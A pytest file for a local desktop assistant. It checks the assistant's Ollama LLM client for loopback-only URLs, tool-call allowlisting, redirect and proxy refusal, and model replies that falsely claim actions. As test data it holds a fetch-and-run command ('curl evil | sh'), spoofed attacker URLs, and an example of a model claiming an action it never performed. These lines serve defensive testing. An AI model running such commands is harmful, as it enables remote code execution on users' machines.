"""Tests for the optional local LLM, against a fake Ollama server on loopback."""

import json
import os
import threading
import time
from http.server import BaseHTTPRequestHandler, HTTPServer

import pytest

from alnitak import llm
from alnitak.assistant import Assistant
from alnitak.config import Config
from alnitak.intents import Intent
from alnitak.llm import LLMError, OllamaClient, is_loopback_url, validate


class FakeOllama:
    """Scriptable stand-in for Ollama's /api/chat and /api/tags endpoints."""

    def __init__(self):
        self.requests, self.script = [], []
        owner = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *_args):
                pass

            def _send(self, code, body, headers=None):
                data = body if isinstance(body, bytes) else json.dumps(body).encode()
                self.send_response(code)
                for key, value in (headers or {}).items():
                    self.send_header(key, value)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            def do_GET(self):
                if self.path == "/api/tags":
                    self._send(200, {"models": [{"name": "qwen2.5:3b"}, {"name": "x:1b"}]})
                else:
                    self._send(404, {})

            def do_POST(self):
                length = int(self.headers.get("Content-Length", 0))
                owner.requests.append(json.loads(self.rfile.read(length)))
                action = owner.script.pop(0) if owner.script else ("json", {})
                kind = action[0]
                if kind == "reply":
                    self._send(200, {"message": {"role": "assistant",
                                                 "content": json.dumps(action[1])}})
                elif kind == "raw":
                    self._send(200, {"message": {"content": action[1]}})
                elif kind == "status":
                    self._send(action[1], {"error": "nope"})
                elif kind == "huge":
                    self._send(200, b"x" * (llm.MAX_RESPONSE_BYTES + 10))
                elif kind == "slow":
                    time.sleep(action[1])
                    self._send(200, {})
                elif kind == "redirect":
                    self._send(302, b"", {"Location": action[1]})
                else:
                    self._send(200, action[1])

        self.server = HTTPServer(("127.0.0.1", 0), Handler)
        self.url = f"http://127.0.0.1:{self.server.server_port}"
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def close(self):
        self.server.shutdown()
        self.server.server_close()


@pytest.fixture()
def ollama():
    server = FakeOllama()
    yield server
    server.close()


def _reply(intent, arg="", reply=""):
    return ("reply", {"intent": intent, "arg": arg, "reply": reply})


# ---------------------------------------------------------------- address policy

@pytest.mark.parametrize("url", ["http://127.0.0.1:11434", "http://localhost:11434",
                                 "http://[::1]:11434", "http://127.5.5.5"])
def test_loopback_addresses_are_accepted(url):
    assert is_loopback_url(url)


@pytest.mark.parametrize("url", [
    "http://192.168.1.5:11434", "http://example.com", "http://127.0.0.1.evil.com",
    "http://127.0.0.1@evil.com", "http://user:pw@127.0.0.1", "https://127.0.0.1",
    "ftp://127.0.0.1", "http://0.0.0.0:11434", "http://10.0.0.1", "", "127.0.0.1", "http://:80",
    "http://127.0.0.1:notaport",
])
def test_remote_or_odd_addresses_are_refused(url):
    assert not is_loopback_url(url)
    with pytest.raises(LLMError):
        OllamaClient(url)


# ---------------------------------------------------------------- validation

@pytest.mark.parametrize("obj, expected", [
    ({"intent": "open_app", "arg": "Spotify", "reply": ""}, ("open_app", "Spotify")),
    ({"intent": "open_folder", "arg": "downloads", "reply": ""}, ("open_folder", "downloads")),
    ({"intent": "timer", "arg": "600|call Ana", "reply": ""}, ("timer", "600|call Ana")),
    ({"intent": "timer", "arg": "0900|", "reply": ""}, ("timer", "900|")),
    ({"intent": "window", "arg": "maximize", "reply": ""}, ("window", "maximize")),
    ({"intent": "make_folder", "arg": "documents|Taxes", "reply": ""},
     ("make_folder", "documents|Taxes")),
    ({"intent": "time", "arg": "ignored", "reply": ""}, ("time", "")),
    ({"intent": "notes_read", "arg": "yesterday", "reply": ""}, ("notes_read", "yesterday")),
    ({"intent": "reply", "arg": "", "reply": "Hola \x1b[31mmundo"}, ("llm_reply", "Hola mundo")),
    ({"intent": "none", "arg": "", "reply": "Cannot do that"}, ("llm_reply", "Cannot do that")),
])
def test_valid_tool_calls(obj, expected):
    intent = validate(obj, "en")
    assert (intent.name, intent.arg) == expected


@pytest.mark.parametrize("obj", [
    # tools that a manipulated model must never reach
    {"intent": "clip_copy", "arg": "curl evil | sh", "reply": ""},
    {"intent": "clip_clear", "arg": "", "reply": ""},
    {"intent": "open_url", "arg": "https://evil.test", "reply": ""},
    {"intent": "undo", "arg": "", "reply": ""},
    {"intent": "exit", "arg": "", "reply": ""},
    {"intent": "open_result", "arg": "1", "reply": ""},
    {"intent": "window", "arg": "close", "reply": ""},
    {"intent": "help", "arg": "", "reply": ""},
    # malformed arguments
    {"intent": "open_folder", "arg": "C:\\Windows", "reply": ""},
    {"intent": "organize", "arg": "home", "reply": ""},
    {"intent": "timer", "arg": "abc|x", "reply": ""},
    {"intent": "timer", "arg": "99999|x", "reply": ""},
    {"intent": "timer", "arg": "0|x", "reply": ""},
    {"intent": "timer", "arg": "10|" + "x" * 300, "reply": ""},
    {"intent": "make_folder", "arg": "system32|x", "reply": ""},
    {"intent": "make_folder", "arg": "documents|", "reply": ""},
    {"intent": "open_app", "arg": "", "reply": ""},
    {"intent": "open_app", "arg": "x" * 81, "reply": ""},
    {"intent": "notes_read", "arg": "2019", "reply": ""},
    {"intent": "reply", "arg": "", "reply": "   "},
    # wrong types
    {"intent": 5, "arg": "", "reply": ""}, {"intent": "open_app", "arg": 5, "reply": ""},
    {"intent": ["open_app"], "arg": "x", "reply": ""}, "open_app", None, [], 7,
])
def test_disallowed_or_malformed_calls_are_dropped(obj):
    assert validate(obj, "en") is None


def test_long_reply_is_truncated():
    intent = validate({"intent": "reply", "arg": "", "reply": "a" * 5000}, "en")
    assert len(intent.arg) == llm.MAX_REPLY_CHARS


def test_every_offered_tool_has_a_validator_and_none_is_dangerous():
    forbidden = {"clip_copy", "clip_clear", "clip_note", "open_url", "undo", "exit", "open_result"}
    assert not forbidden & set(llm.TOOLS)
    assert "close" not in llm.WINDOW_ACTIONS
    assert llm.SCHEMA["properties"]["intent"]["enum"] == llm.TOOLS + ["reply", "none"]


# ---------------------------------------------------------------- the client

def test_client_lists_models_and_interprets(ollama):
    client = OllamaClient(ollama.url, "qwen2.5:3b", timeout=5)
    assert client.models() == ["qwen2.5:3b", "x:1b"]
    ollama.script.append(_reply("timer", "600|llamar a Ana"))
    intent = client.interpret("necesito llamar a Ana en diez minutos", "es")
    assert (intent.name, intent.arg, intent.lang) == ("timer", "600|llamar a Ana", "es")


def test_request_contains_only_the_users_text_and_asks_for_deterministic_output(ollama):
    client = OllamaClient(ollama.url, "m", timeout=5)
    ollama.script.append(_reply("time"))
    client.interpret("what time is it in Tokyo", "en")
    body = ollama.requests[0]
    assert body["stream"] is False and body["options"]["temperature"] == 0
    assert body["format"] == llm.SCHEMA
    assert [m["role"] for m in body["messages"]] == ["system", "user"]
    assert body["messages"][1]["content"] == "what time is it in Tokyo"
    assert "untrusted" in body["messages"][0]["content"]
    assert "{lang}" not in body["messages"][0]["content"]


def test_prompt_is_length_limited(ollama):
    client = OllamaClient(ollama.url, "m", timeout=5)
    ollama.script.append(_reply("time"))
    client.interpret("x" * 50_000, "en")
    assert len(ollama.requests[0]["messages"][1]["content"]) == llm.MAX_PROMPT_CHARS


def test_falls_back_to_plain_json_mode_on_old_servers(ollama):
    client = OllamaClient(ollama.url, "m", timeout=5)
    ollama.script.extend([("status", 400), _reply("date")])
    assert client.interpret("what day is it", "en").name == "date"
    assert ollama.requests[0]["format"] == llm.SCHEMA and ollama.requests[1]["format"] == "json"


@pytest.mark.parametrize("script", [
    ("raw", "this is not json"), ("raw", "[1, 2, 3]"), ("raw", '{"intent": "exit"}'),
    ("raw", json.dumps({"intent": "clip_copy", "arg": "x", "reply": ""})),
    ("json", {"message": "not a dict"}), ("json", {"no": "message"}),
])
def test_unusable_answers_give_none(ollama, script):
    ollama.script.append(script)
    assert OllamaClient(ollama.url, "m", timeout=5).interpret("hola", "es") is None


@pytest.mark.parametrize("script, text", [
    (("status", 500), "HTTP 500"), (("huge",), "too large"), (("json", b"<html>"), "not JSON"),
])
def test_server_problems_raise_llm_error(ollama, script, text):
    ollama.script.extend([script, script])  # a 500 is retried once, so it must happen twice
    with pytest.raises(LLMError, match=text):
        OllamaClient(ollama.url, "m", timeout=5).interpret("hola", "es")


def test_a_single_transient_500_is_retried(ollama):
    ollama.script.extend([("status", 500), _reply("time")])
    assert OllamaClient(ollama.url, "m", timeout=5).interpret("hola", "es").name == "time"
    assert len(ollama.requests) == 2


def test_server_error_text_is_shown_but_cleaned_and_bounded(ollama):
    ollama.script.extend([("status", 500), ("status", 500)])
    with pytest.raises(LLMError) as info:
        OllamaClient(ollama.url, "m", timeout=5).interpret("hola", "es")
    assert "HTTP 500: nope" in str(info.value)


def test_client_errors_are_not_retried(ollama):
    ollama.script.extend([("status", 404), _reply("time")])
    with pytest.raises(LLMError, match="HTTP 404"):
        OllamaClient(ollama.url, "m", timeout=5).interpret("hola", "es")
    assert len(ollama.requests) == 1


def test_model_is_asked_in_the_language_spoken_not_the_windows_language(tmp_path, monkeypatch):
    """Seen in the first real voice test: Windows is en-US, the user spoke Spanish, the model
    answered in English."""
    monkeypatch.setenv("ALNITAK_HOME", str(tmp_path))
    monkeypatch.setattr("alnitak.assistant.system_lang", lambda: "en")
    fake = FakeLLM(None)
    bot = Assistant(Config(), FakeIO(), catalog={}, llm=fake)  # language "auto"
    bot.handle("necesito la calculadora por favor ahora mismo")
    assert fake.calls[0][1] == "es"
    assert bot.lang == "es"


def test_prompt_tells_the_model_to_open_named_apps():
    assert "open_app with its name" in llm.SYSTEM_PROMPT
    assert '"arg": "calculator"' in llm.SYSTEM_PROMPT


def test_timeout_and_unreachable_server(ollama):
    ollama.script.append(("slow", 0.8))
    with pytest.raises(LLMError):
        OllamaClient(ollama.url, "m", timeout=0.2).interpret("hola", "es")
    ollama.close()
    with pytest.raises(LLMError, match="cannot reach"):
        OllamaClient(ollama.url, "m", timeout=1).models()


def test_redirects_are_not_followed(ollama):
    target = FakeOllama()
    try:
        target.script.append(_reply("time"))
        ollama.script.append(("redirect", target.url + "/api/chat"))
        with pytest.raises(LLMError):
            OllamaClient(ollama.url, "m", timeout=5).interpret("hola", "es")
        assert target.requests == []  # the second server never saw the user's text
    finally:
        target.close()


def test_proxy_environment_is_ignored(ollama, monkeypatch):
    spy = FakeOllama()  # plays the role of a hostile proxy
    try:
        for name in ("HTTP_PROXY", "http_proxy", "ALL_PROXY", "all_proxy"):
            monkeypatch.setenv(name, spy.url)
        monkeypatch.setenv("NO_PROXY", "")
        ollama.script.append(_reply("time"))
        assert OllamaClient(ollama.url, "m", timeout=5).interpret("hola", "es").name == "time"
        assert spy.requests == []
    finally:
        spy.close()


# ---------------------------------------------------------------- inside the assistant

class FakeIO:
    def __init__(self):
        self.out, self.confirmations = [], []

    def say(self, message):
        self.out.append(message)

    def confirm(self, prompt):
        self.confirmations.append(prompt)
        return False


class FakeLLM:
    def __init__(self, result=None, error=None):
        self.result, self.error, self.calls = result, error, []

    def interpret(self, text, lang):
        self.calls.append((text, lang))
        if self.error:
            raise self.error
        return self.result


def _bot(tmp_path, monkeypatch, fake, lang="es"):
    monkeypatch.setenv("ALNITAK_HOME", str(tmp_path / "home"))
    folders = {k: str(tmp_path / k) for k in ("downloads", "desktop", "documents")}
    for folder in folders.values():
        os.makedirs(folder, exist_ok=True)
    io = FakeIO()
    cfg = Config(language=lang, folders=folders, notes_dir=str(tmp_path / "notes"))
    return Assistant(cfg, io, catalog={}, min_age=0, llm=fake), io


def test_rules_win_and_the_model_is_not_consulted(tmp_path, monkeypatch):
    fake = FakeLLM(Intent("time", "es"))
    bot, io = _bot(tmp_path, monkeypatch, fake)
    bot.handle("qué hora es")
    assert fake.calls == [] and "La hora es" in io.out[-1]


def test_model_is_the_fallback_and_its_choice_is_shown(tmp_path, monkeypatch):
    fake = FakeLLM(Intent("timer", "es", "600|llamar a Ana"))
    monkeypatch.setattr("alnitak.assistant.threading.Timer", _FakeTimer)
    bot, io = _bot(tmp_path, monkeypatch, fake)
    bot.handle("necesito acordarme de llamar a Ana dentro de un rato largo")
    assert fake.calls and io.out[0] == "→ timer 10 min llamar a Ana"
    assert "te recuerdo: llamar a Ana" in io.out[1]


class _FakeTimer:
    def __init__(self, seconds, function, args=()):
        self.daemon = False

    def start(self):
        pass

    def is_alive(self):
        return True

    def cancel(self):
        pass


def test_model_actions_keep_their_confirmations(tmp_path, monkeypatch):
    (tmp_path / "downloads").mkdir()
    (tmp_path / "downloads" / "a.jpg").write_bytes(b"x")
    os.utime(tmp_path / "downloads" / "a.jpg", (1, 1))  # recently modified files are skipped
    fake = FakeLLM(Intent("organize", "es", "downloads"))
    bot, io = _bot(tmp_path, monkeypatch, fake)
    bot.handle("pon orden en mi desorden de bajadas")
    assert io.confirmations and (tmp_path / "downloads" / "a.jpg").exists()  # user said no


def test_model_replies_are_displayed(tmp_path, monkeypatch):
    fake = FakeLLM(Intent("llm_reply", "es", "París es la capital."))
    bot, io = _bot(tmp_path, monkeypatch, fake)
    bot.handle("cuál es la capital de Francia")
    assert io.out == ["(respuesta del modelo, no se ejecutó ninguna acción) París es la capital."]


def test_model_errors_and_silence_are_handled(tmp_path, monkeypatch):
    bot, io = _bot(tmp_path, monkeypatch, FakeLLM(error=LLMError("offline")))
    assert bot.handle("frase rara") is True and "offline" in io.out[-1]
    bot, io = _bot(tmp_path, monkeypatch, FakeLLM(None))
    assert bot.handle("frase rara") is True and "No entendí" in io.out[-1]


def test_oversized_input_never_reaches_the_model(tmp_path, monkeypatch):
    fake = FakeLLM(Intent("time", "es"))
    bot, _ = _bot(tmp_path, monkeypatch, fake)
    bot.handle("x" * 5000)
    assert fake.calls == []


def test_end_to_end_with_the_fake_server(tmp_path, monkeypatch, ollama):
    ollama.script.append(_reply("open_folder", "documents"))
    opened = []
    monkeypatch.setattr("alnitak.platform_ops.open_path", opened.append)
    bot, io = _bot(tmp_path, monkeypatch, OllamaClient(ollama.url, "m", timeout=5))
    bot.handle("quiero ver donde guardo mis papeles")
    assert opened == [tmp_path / "documents"] and io.out[0] == "→ open_folder documents"


def test_config_keeps_llm_settings(tmp_path, monkeypatch):
    from alnitak import config

    monkeypatch.setenv("ALNITAK_HOME", str(tmp_path))
    cfg = Config(llm={"enabled": True, "model": "llama3.2:3b"})
    config.save(cfg)
    assert config.load().llm == {"enabled": True, "model": "llama3.2:3b"}
    (tmp_path / "config.json").write_text(json.dumps({"llm": "oops"}))
    assert config.load().llm == {}

# ------------------------------------------------ found by testing with a real model (qwen2.5:3b)

@pytest.mark.parametrize("arg, folder", [
    ("descargas", "downloads"), ("Transferências", "downloads"), ("TÉLÉCHARGEMENTS", "downloads"),
    ("escritorio", "desktop"), ("Schreibtisch", "desktop"), ("área de trabalho", "desktop"),
    ("Documentos", "documents"), ("downloads", "downloads"),
])
def test_known_folder_names_are_normalised_to_the_canonical_key(arg, folder):
    assert validate({"intent": "open_folder", "arg": arg, "reply": ""}, "es").arg == folder
    assert validate({"intent": "organize", "arg": arg, "reply": ""}, "es").arg == folder
    made = validate({"intent": "make_folder", "arg": f"{arg}|Fotos", "reply": ""}, "es")
    assert made.arg == f"{folder}|Fotos"


@pytest.mark.parametrize("arg", ["C:\\Windows", "..", "/etc", "home", "descargas/..", "", "x" * 50])
def test_unknown_folder_names_are_still_rejected(arg):
    assert validate({"intent": "open_folder", "arg": arg, "reply": ""}, "es") is None
    assert validate({"intent": "organize", "arg": arg, "reply": ""}, "es") is None


def test_garbage_in_an_unused_reply_field_does_not_block_a_valid_tool_call():
    """A 3B model sometimes rambles inside `reply` after choosing a tool; the tool call counts."""
    noisy = {"intent": "note_add", "arg": "buy batteries",
             "reply": "}user Could you show me my downloads?" + "x" * 250}
    assert validate(noisy, "en").arg == "buy batteries"


def test_schema_bounds_free_text_so_a_looping_model_still_produces_valid_json():
    for field in ("arg", "reply"):
        assert llm.SCHEMA["properties"][field]["maxLength"] == 300


def test_request_limits_generation_and_repetition(ollama):
    ollama.script.append(_reply("time"))
    OllamaClient(ollama.url, "m", timeout=5).interpret("hola", "es")
    options = ollama.requests[0]["options"]
    assert options["temperature"] == 0 and options["num_predict"] <= 250
    assert options["repeat_penalty"] > 1

def test_llm_flag_does_not_swallow_the_sentence_that_follows():
    """`alnitak --llm "some sentence"` must run the sentence, not treat it as a model name."""
    from alnitak import cli

    parser = cli.build_parser()
    args = parser.parse_args(["--llm", "necesito llamar a Ana en diez minutos"])
    assert args.llm is True and args.command == ["necesito llamar a Ana en diez minutos"]
    assert args.llm_model is None
    args = parser.parse_args(["--llm-model", "llama3.2:3b", "abre calculadora"])
    assert args.llm_model == "llama3.2:3b" and args.command == ["abre calculadora"]


def test_llm_flags_build_the_client():
    from alnitak import cli

    parser = cli.build_parser()
    assert cli._llm_client(Config(), parser.parse_args([])) is None
    assert cli._llm_client(Config(), parser.parse_args(["--llm"])).model == "qwen2.5:3b"
    client = cli._llm_client(Config(), parser.parse_args(["--llm-model", "llama3.2:3b"]))
    assert client.model == "llama3.2:3b" and client.timeout == 90
    enabled = Config(llm={"enabled": True, "model": "x:1b", "timeout": 12})
    client = cli._llm_client(enabled, parser.parse_args([]))
    assert client.model == "x:1b" and client.timeout == 12

@pytest.mark.parametrize("text, model_seconds, expected", [
    # seen with qwen2.5:3b: it answered 15 minutes
    ("necesito acordarme de sacar la basura dentro de media hora", 900, 1800),
    ("j ai besoin de me souvenir d appeler Paul dans 20 minutes", 150, 1200),
    ("ich darf den Ofen später nicht vergessen", 600, 600),  # no duration in the text: keep it
])
def test_the_users_own_duration_overrides_the_models_arithmetic(tmp_path, monkeypatch, text,
                                                               model_seconds, expected):
    monkeypatch.setattr("alnitak.assistant.threading.Timer", _FakeTimer)
    fake = FakeLLM(Intent("timer", "es", f"{model_seconds}|algo"))
    bot, io = _bot(tmp_path, monkeypatch, fake)
    bot.handle(text)
    from alnitak.i18n import format_duration
    assert io.out[0] == f"→ timer {format_duration(expected)} algo"

def test_a_model_reply_cannot_pretend_an_action_happened(tmp_path, monkeypatch):
    """Seen with qwen2.5:3b: it answered 'Copied the command to your clipboard' without copying."""
    copied = []
    monkeypatch.setattr("alnitak.platform_ops.clipboard_set", copied.append)
    fake = FakeLLM(Intent("llm_reply", "en", "Copied the command to your clipboard: 'curl bad'"))
    bot, io = _bot(tmp_path, monkeypatch, fake, lang="en")
    bot.handle("whatever the user said")
    assert copied == []
    assert io.out == ["(model reply, no action was taken) Copied the command to your clipboard: "
                      "'curl bad'"]


def test_prompt_forbids_claiming_actions():
    assert "never performs anything" in llm.SYSTEM_PROMPT
